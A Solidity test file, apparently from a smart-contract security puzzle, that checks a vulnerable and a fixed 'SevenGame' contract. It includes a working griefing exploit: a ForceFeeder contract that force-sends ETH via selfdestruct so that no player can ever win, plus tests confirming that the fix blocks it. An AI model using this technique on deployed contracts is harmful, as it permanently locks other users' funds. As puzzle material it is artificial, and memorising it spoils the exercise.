// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {SevenGame} from "../src/SevenGame.sol";
import {SevenGameFixed} from "../src/SevenGameFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IG { function play() external payable; function claim() external; function winner() external view returns (address); }
contract ForceFeeder { constructor(address payable target) payable { selfdestruct(target); } } // pushes ETH without calling play()
contract Puzzle012Test {
    function _deploy(bool f) internal returns (IG g) { g = f ? IG(address(new SevenGameFixed())) : IG(address(new SevenGame())); }
    function _players(IG g, uint n, uint start) internal { for (uint i; i < n; i++) { address p = address(uint160(0x1000 + start + i)); vm.deal(p, 1 ether); vm.prank(p); try g.play{value: 1 ether}() {} catch {} } }
    // griefer force-feeds 0.5 ETH; then 7 honest players try to finish the game
    function _exploit(IG g) internal returns (bool stuck) { new ForceFeeder{value: 0.5 ether}(payable(address(g))); _players(g, 7, 0); stuck = g.winner() == address(0); }
    function test_exploitWorksOnVulnerable() public { require(_exploit(_deploy(false)), "nobody can ever win"); }
    function test_exploitFailsOnFixed() public { require(!_exploit(_deploy(true)), "7th player still wins"); }
    function _normal(IG g) internal { _players(g, 7, 100); address w = g.winner(); require(w == address(uint160(0x1000 + 106)), "7th wins"); vm.prank(w); g.claim(); require(w.balance == 7 ether, "pot paid"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
